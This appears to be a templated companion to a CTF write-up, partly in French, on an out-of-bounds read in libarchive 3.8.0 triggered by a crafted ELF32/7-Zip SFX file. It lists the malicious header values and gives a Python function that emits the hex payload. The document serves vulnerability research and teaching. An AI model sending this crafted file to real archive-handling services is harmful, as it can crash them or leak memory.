# VULN#007 — libarchive 7-Zip SFX OOB Read

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E2AFF4F1849AB720`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: vuln-research/vuln007-libarchive-7z.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln007-libarchive-7z.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Un service d'inspection d'archives charge le fichier envoyé et en liste le contenu. Il est construit sur libarchive (version 3.8.0), la bibliothèque open-source de lecture/écriture d'archives utilisée par bsdtar, cmake, pkg, FreeBSD, macOS et de nombreux outils. Protocole : identique aux autres challenges vuln research — 4 octets big-endian pour la taille, suivis des octets bruts du fichier.

## Concept

Un service d'inspection d'archives charge le fichier envoyé et en liste le contenu. Il est construit sur libarchive (version 3.8.0), la bibliothèque open-source de lecture/écriture d'archives utilisée par bsdtar, cmake, pkg, FreeBSD, macOS et de nombreux outils. Protocole : identique aux autres challenges vuln research — 4 octets big-endian pour la taille, suivis des octets bruts du fichier.

## Objective

Reproduce the documented solution for VULN#007 — libarchive 7-Zip SFX OOB Read and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Construction du ELF32 malveillant
- Flag

## Tools

python, file

## Phases

### analysis: 1. Construction du ELF32 malveillant

Un ELF32 little-endian minimal de 81 octets, sans contenu réel, avec les champs de section-header table calibrés pour déclencher l'OOB : Champs clés : e_shoff = 0x32 — offset de la section header table (dans le fichier) e_shentsize = 0x01 — taille d'une entrée (anormalement petit) e_shnum = 0x01 — nombre de sections e_shstrndx = 0x0047 — index de la section string table Le calcul h + 0x0047 * 0x01 + 0x10 = h + 0x57 dépasse largement le buffer de 1 * 1 = 1 octet alloué par archive_read_ahead().

```python
def build_7z():
    return bytes.fromhex(
        "7f454c46010101006000000840000000"
        "000000003200000034002000010000"
        "0000000000000000000000000000"
        "474900010001000000"
        "504b0070ff7f0000"
        "00000000000008000000b801000000cd800000"
    )
```

### flag_recovery: Flag

Write-up par k1lls3vr4q — BUG|PWN CTF · VULN#007.*

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `vuln-research/vuln007-libarchive-7z.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln007-libarchive-7z.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
